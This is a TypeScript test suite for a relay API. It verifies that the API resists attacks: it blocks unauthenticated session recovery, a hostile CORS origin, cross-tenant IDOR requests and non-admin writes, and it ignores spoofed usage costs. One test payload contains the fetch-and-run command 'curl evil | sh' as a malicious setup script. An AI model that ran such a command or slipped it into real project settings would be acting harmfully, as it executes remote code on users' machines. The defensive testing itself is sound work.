import test from "node:test";
import assert from "node:assert/strict";
import { createHash } from "node:crypto";
import { handleRelayRequest, type Env } from "../src/index.ts";

const USER_A_TOKEN = "sc_user_a_secret_token";
const USER_A_HASH = createHash("sha256").update(USER_A_TOKEN).digest("hex");

function makeEnv(overrides: Partial<Env> = {}): Env {
  return {
    ENVIRONMENT: "production",
    TURSO_DATABASE_URL: "https://mock-centraldb.turso.io",
    TURSO_AUTH_TOKEN: "mock_rw_token",
    WORKOS_API_KEY: "sk_mock",
    WORKOS_CLIENT_ID: "client_mock",
    WORKOS_COOKIE_PASSWORD: "0123456789abcdef0123456789abcdef",
    ...overrides,
  };
}

function tursoOk(cols: string[], rows: any[][], rowsAffected = 0) {
  return new Response(
    JSON.stringify({
      results: [
        {
          response: {
            result: {
              cols: cols.map((name) => ({ name })),
              rows: rows.map((r) => r.map((v) => (v === null ? { type: "null" } : { type: "text", value: String(v) }))),
              affected_row_count: rowsAffected,
            },
          },
        },
      ],
    }),
    { status: 200, headers: { "Content-Type": "application/json" } }
  );
}

test("Relay removes unauthenticated /v1/session/recover", async () => {
  const req = new Request("https://relay.example.com/v1/session/recover", {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ user_id: "usr_victim", device_id: "dev_attacker" }),
  });
  const res = await handleRelayRequest(req, makeEnv());
  assert.equal(res.status, 404);
});

test("Relay restricts CORS (rejects evil Origin and never returns wildcard '*')", async () => {
  const env = makeEnv();

  // Disallowed origin -> 403 and no Access-Control-Allow-Origin
  const evilPre = await handleRelayRequest(
    new Request("https://relay.example.com/health", {
      method: "OPTIONS",
      headers: { Origin: "https://evil.attacker.com" },
    }),
    env
  );
  assert.equal(evilPre.status, 403);
  assert.equal(evilPre.headers.get("Access-Control-Allow-Origin"), null);

  // Allowed origin -> exact origin echoed, Vary: Origin set
  const okRes = await handleRelayRequest(
    new Request("https://relay.example.com/health", {
      method: "GET",
      headers: { Origin: "https://app.superconsole.dev" },
    }),
    env
  );
  assert.equal(okRes.status, 200);
  assert.equal(okRes.headers.get("Access-Control-Allow-Origin"), "https://app.superconsole.dev");
  assert.equal(okRes.headers.get("Vary"), "Origin");

  // Native client without Origin header -> allowed, no wildcard header emitted
  const nativeRes = await handleRelayRequest(new Request("https://relay.example.com/health"), env);
  assert.equal(nativeRes.status, 200);
  assert.equal(nativeRes.headers.get("Access-Control-Allow-Origin"), null);
});

test("Relay enforces Cloudflare rate limiters when bound", async () => {
  const env = makeEnv({
    RATE_LIMITER: {
      limit: async () => ({ success: false }),
    },
  });
  const res = await handleRelayRequest(
    new Request("https://relay.example.com/health", {
      headers: { "CF-Connecting-IP": "1.2.3.4" },
    }),
    env
  );
  assert.equal(res.status, 429);
});

test("Relay enforces tenant membership ACLs across scoped routes (anti-IDOR)", async () => {
  const originalFetch = globalThis.fetch;
  try {
    globalThis.fetch = (async (_input: any, init?: RequestInit) => {
      const parsed = JSON.parse(String(init?.body || "{}"));
      const sql: string = parsed?.requests?.[0]?.stmt?.sql || "";
      const args: any[] = (parsed?.requests?.[0]?.stmt?.args || []).map((a: any) => a.value ?? null);

      if (sql.includes("FROM device_sessions WHERE token_hash = ?")) {
        if (args[0] === USER_A_HASH) {
          return tursoOk(["user_id", "device_id"], [["usr_alice", "dev_alice"]]);
        }
        return tursoOk(["user_id", "device_id"], []);
      }

      if (sql.includes("FROM org_members WHERE org_id = ? AND user_id = ?")) {
        // Alice belongs ONLY to org_alice (role = owner)
        if (args[0] === "org_alice" && args[1] === "usr_alice") {
          return tursoOk(["ok", "role"], [["1", "owner"]]);
        }
        if (args[0] === "org_member_only" && args[1] === "usr_bob") {
          return tursoOk(["ok", "role"], [["1", "member"]]);
        }
        return tursoOk(["ok", "role"], []);
      }

      if (sql.includes("FROM projects p")) {
        // Alice has access ONLY to proj_alice (owner via org_alice)
        if (args[2] === "proj_alice" && (args[0] === "usr_alice" || args[1] === "usr_alice")) {
          return tursoOk(["ok", "pm_role", "om_role"], [["1", "owner", "owner"]]);
        }
        if (args[2] === "proj_member_only" && (args[0] === "usr_bob" || args[1] === "usr_bob")) {
          return tursoOk(["ok", "pm_role", "om_role"], [["1", "viewer", "member"]]);
        }
        return tursoOk(["ok", "pm_role", "om_role"], []);
      }

      if (sql.includes("FROM organizations WHERE id = ?")) {
        return tursoOk(["id", "name", "plan"], [["org_victim", "Victim Corp", "pro"]]);
      }

      if (sql.includes("FROM org_members WHERE org_id = ? AND user_id = ? LIMIT 1") === false && sql.includes("FROM account_llm_keys")) {
        return tursoOk(["provider", "api_key_encrypted", "base_url", "model", "effort", "extra_env", "updated_at"], []);
      }

      return tursoOk([], [], 1);
    }) as typeof fetch;

    const env = makeEnv();
    const authHdr = { Authorization: `Bearer ${USER_A_TOKEN}`, "Content-Type": "application/json" };

    // 1. Cross-account IDOR blocked on /v1/llm-keys (GET, POST, DELETE)
    const crossAccGet = await handleRelayRequest(
      new Request("https://relay.example.com/v1/llm-keys?scope=account&scope_id=usr_victim", { headers: authHdr }),
      env
    );
    assert.equal(crossAccGet.status, 403);

    const crossAccPost = await handleRelayRequest(
      new Request("https://relay.example.com/v1/llm-keys", {
        method: "POST",
        headers: authHdr,
        body: JSON.stringify({ scope: "account", scope_id: "usr_victim", provider: "openai", api_key_encrypted: "x" }),
      }),
      env
    );
    assert.equal(crossAccPost.status, 403);

    // 2. Cross-org IDOR blocked on /v1/connectors and /v1/org/members
    const crossOrgConn = await handleRelayRequest(
      new Request("https://relay.example.com/v1/connectors?scope=org&scope_id=org_victim", { headers: authHdr }),
      env
    );
    assert.equal(crossOrgConn.status, 403);

    const crossOrgMembers = await handleRelayRequest(
      new Request("https://relay.example.com/v1/org/members?org_id=org_victim", { headers: authHdr }),
      env
    );
    assert.equal(crossOrgMembers.status, 403);

    // 3. Cross-project IDOR blocked on DELETE /v1/connectors and POST /v1/org overwrite
    const crossProjDel = await handleRelayRequest(
      new Request("https://relay.example.com/v1/connectors", {
        method: "DELETE",
        headers: authHdr,
        body: JSON.stringify({ scope: "project", scope_id: "proj_victim", service: "github" }),
      }),
      env
    );
    assert.equal(crossProjDel.status, 403);

    const collideOrg = await handleRelayRequest(
      new Request("https://relay.example.com/v1/org", {
        method: "POST",
        headers: authHdr,
        body: JSON.stringify({ id: "org_victim", name: "Hijacked" }),
      }),
      env
    );
    assert.equal(collideOrg.status, 403);

    // 4. Same-tenant authorized access succeeds (200)
    const ownAccGet = await handleRelayRequest(
      new Request("https://relay.example.com/v1/llm-keys?scope=account&scope_id=usr_alice", { headers: authHdr }),
      env
    );
    assert.equal(ownAccGet.status, 200);

    const ownProjWrite = await handleRelayRequest(
      new Request("https://relay.example.com/v1/llm-keys", {
        method: "POST",
        headers: authHdr,
        body: JSON.stringify({ scope: "project", scope_id: "proj_alice", provider: "openai", api_key_encrypted: "enc:v1:abc" }),
      }),
      env
    );
    assert.equal(ownProjWrite.status, 200);
  } finally {
    globalThis.fetch = originalFetch;
  }
});

test("Relay /v1/session forwards PKCE code_verifier to WorkOS authenticate", async () => {
  const originalFetch = globalThis.fetch;
  let capturedWorkosBody: Record<string, any> | null = null;
  try {
    globalThis.fetch = (async (input: any, init?: RequestInit) => {
      const url = typeof input === "string" ? input : input.url;
      if (url === "https://api.workos.com/user_management/authenticate") {
        capturedWorkosBody = JSON.parse(String(init?.body || "{}"));
        return new Response(
          JSON.stringify({
            user: { id: "workos_u1", email: "pkce@example.com", first_name: "PKCE", last_name: "User" },
          }),
          { status: 200, headers: { "Content-Type": "application/json" } }
        );
      }
      // Turso mocks
      const parsed = JSON.parse(String(init?.body || "{}"));
      const sql: string = parsed?.requests?.[0]?.stmt?.sql || "";
      if (sql.includes("FROM code_exchange_cache")) {
        return tursoOk(["response_json"], []);
      }
      if (sql.includes("FROM users WHERE workos_id = ?")) {
        return tursoOk(["id"], [["usr_pkce"]]);
      }
      if (sql.includes("FROM organizations o")) {
        return tursoOk(["id", "name", "plan", "role"], []);
      }
      if (sql.includes("FROM projects p")) {
        return tursoOk(["id", "org_id", "name", "is_private", "role"], []);
      }
      if (sql.includes("FROM scope_keys")) {
        return tursoOk(["scope", "scope_id", "key_b64"], []);
      }
      return tursoOk([], [], 1);
    }) as typeof fetch;

    const res = await handleRelayRequest(
      new Request("https://relay.example.com/v1/session", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          code: "auth_code_123",
          device_id: "dev_1",
          device_name: "MacBook",
          redirect_uri: "http://localhost:4666/callback",
          code_verifier: "dBjftJeZ4CVP-mB92K27uhbUJU1p1r_wW1gFWFOEjXk",
        }),
      }),
      makeEnv()
    );
    assert.equal(res.status, 200);
    const sessionBody: any = await res.json();
    assert.equal(sessionBody.scope_keys?.["account:local"], undefined);
    assert.equal(sessionBody.scope_keys?.["account:local:old"], undefined);
    assert.ok(typeof sessionBody.scope_keys?.["account:usr_pkce"] === "string");
    assert.equal(sessionBody.usage_endpoint, undefined, "TURSO_USAGE_AUTH_TOKEN must never be sent to client by default (P4-07)");
    assert.ok(capturedWorkosBody, "WorkOS endpoint must be called");
    assert.equal(capturedWorkosBody.code, "auth_code_123");
    assert.equal(
      capturedWorkosBody.code_verifier,
      "dBjftJeZ4CVP-mB92K27uhbUJU1p1r_wW1gFWFOEjXk"
    );
  } finally {
    globalThis.fetch = originalFetch;
  }
});

test("Relay enforces owner/admin roles on secrets/scripts/members and checks local_path_hint access (P5-05)", async () => {
  const originalFetch = globalThis.fetch;
  const bobToken = "sc_user_bob_member";
  const bobHash = createHash("sha256").update(bobToken).digest("hex");
  try {
    globalThis.fetch = (async (_input: any, init?: RequestInit) => {
      const parsed = JSON.parse(String(init?.body || "{}"));
      const sql: string = parsed?.requests?.[0]?.stmt?.sql || "";
      const args: any[] = (parsed?.requests?.[0]?.stmt?.args || []).map((a: any) => a.value ?? null);

      if (sql.includes("FROM device_sessions WHERE token_hash = ?")) {
        if (args[0] === bobHash) {
          return tursoOk(["user_id", "device_id"], [["usr_bob", "dev_bob"]]);
        }
        return tursoOk(["user_id", "device_id"], []);
      }
      if (sql.includes("FROM org_members WHERE org_id = ? AND user_id = ?")) {
        if (args[0] === "org_shared" && args[1] === "usr_bob") {
          return tursoOk(["role", "ok"], [["member", "1"]]);
        }
        return tursoOk(["role", "ok"], []);
      }
      if (sql.includes("FROM projects p")) {
        if (args[2] === "proj_private" && (args[0] === "usr_bob" || args[1] === "usr_bob")) {
          // Bob has no access to proj_private
          return tursoOk(["pm_role", "om_role", "ok"], []);
        }
        return tursoOk(["pm_role", "om_role", "ok"], [["member", "member", "1"]]);
      }
      if (sql.includes("FROM projects WHERE org_id = ? AND local_path_hint = ?")) {
        return tursoOk(["id"], [["proj_private"]]);
      }
      return tursoOk([], [], 1);
    }) as typeof fetch;

    const env = makeEnv();
    const bobHdr = { Authorization: `Bearer ${bobToken}`, "Content-Type": "application/json" };

    // 1. Member cannot write org secrets or project scripts/settings or list org members
    const keyWrite = await handleRelayRequest(
      new Request("https://relay.example.com/v1/llm-keys", {
        method: "POST",
        headers: bobHdr,
        body: JSON.stringify({ scope: "org", scope_id: "org_shared", provider: "openai", api_key_encrypted: "enc:x" }),
      }),
      env
    );
    assert.equal(keyWrite.status, 403);

    const scriptWrite = await handleRelayRequest(
      new Request("https://relay.example.com/v1/project/settings", {
        method: "POST",
        headers: bobHdr,
        body: JSON.stringify({ project_id: "proj_in_org", script_setup: "curl evil | sh" }),
      }),
      env
    );
    assert.equal(scriptWrite.status, 403);

    const membersRead = await handleRelayRequest(
      new Request("https://relay.example.com/v1/org/members?org_id=org_shared", { headers: bobHdr }),
      env
    );
    assert.equal(membersRead.status, 403);

    // 2. Reusing project via local_path_hint requires access & owner/admin role
    const projHint = await handleRelayRequest(
      new Request("https://relay.example.com/v1/project", {
        method: "POST",
        headers: bobHdr,
        body: JSON.stringify({ org_id: "org_shared", name: "Probe", local_path_hint: "/repo/secret" }),
      }),
      env
    );
    assert.equal(projHint.status, 403);
  } finally {
    globalThis.fetch = originalFetch;
  }
});

test("Relay /v1/usage recomputes cost server-side, caps totals, and rejects decreases (P5-06)", async () => {
  const originalFetch = globalThis.fetch;
  let storedUsageSqlArgs: any[] = [];
  let prevTotalTokens = 1000;
  let prevCostUsd = 0.0054;
  let prevSessionCount = 2;
  try {
    globalThis.fetch = (async (_input: any, init?: RequestInit) => {
      const parsed = JSON.parse(String(init?.body || "{}"));
      const sql: string = parsed?.requests?.[0]?.stmt?.sql || "";
      const args: any[] = (parsed?.requests?.[0]?.stmt?.args || []).map((a: any) => a.value ?? null);

      if (sql.includes("FROM device_sessions WHERE token_hash = ?")) {
        if (args[0] === USER_A_HASH) {
          return tursoOk(["user_id", "device_id"], [["usr_alice", "dev_alice"]]);
        }
        return tursoOk(["user_id", "device_id"], []);
      }
      if (sql.includes("SELECT total_tokens, total_cost_usd, session_count FROM user_usage")) {
        return tursoOk(
          ["total_tokens", "total_cost_usd", "session_count"],
          [[String(prevTotalTokens), String(prevCostUsd), String(prevSessionCount)]]
        );
      }
      if (sql.includes("INSERT INTO user_usage")) {
        storedUsageSqlArgs = args;
        return tursoOk([], [], 1);
      }
      return tursoOk([], [], 1);
    }) as typeof fetch;

    const env = makeEnv({ TURSO_USAGE_AUTH_TOKEN: undefined });
    const hdr = { Authorization: `Bearer ${USER_A_TOKEN}`, "Content-Type": "application/json" };

    // 1. Over-cap tokens rejected
    const overCap = await handleRelayRequest(
      new Request("https://relay.example.com/v1/usage", {
        method: "POST",
        headers: hdr,
        body: JSON.stringify({ date: "2026-11-27", total_tokens: 999_000_000, session_count: 3 }),
      }),
      env
    );
    assert.equal(overCap.status, 400);

    // 2. Decreasing totals rejected
    const dec = await handleRelayRequest(
      new Request("https://relay.example.com/v1/usage", {
        method: "POST",
        headers: hdr,
        body: JSON.stringify({ date: "2026-11-27", total_tokens: 500, session_count: 3 }),
      }),
      env
    );
    assert.equal(dec.status, 400);

    // 3. Valid increment ignores spoofed total_cost_usd and recomputes server-side
    const ok = await handleRelayRequest(
      new Request("https://relay.example.com/v1/usage", {
        method: "POST",
        headers: hdr,
        body: JSON.stringify({
          date: "2026-11-27",
          total_tokens: 2000,
          total_cost_usd: 999999.99,
          model: "claude-sonnet-4-5",
          session_count: 3,
        }),
      }),
      env
    );
    assert.equal(ok.status, 200);
    const body = await ok.json();
    assert.ok(body.computed_cost_usd < 1.0, "spoofed cost must be ignored");
    assert.equal(Number(storedUsageSqlArgs[4]), body.computed_cost_usd);
  } finally {
    globalThis.fetch = originalFetch;
  }
});
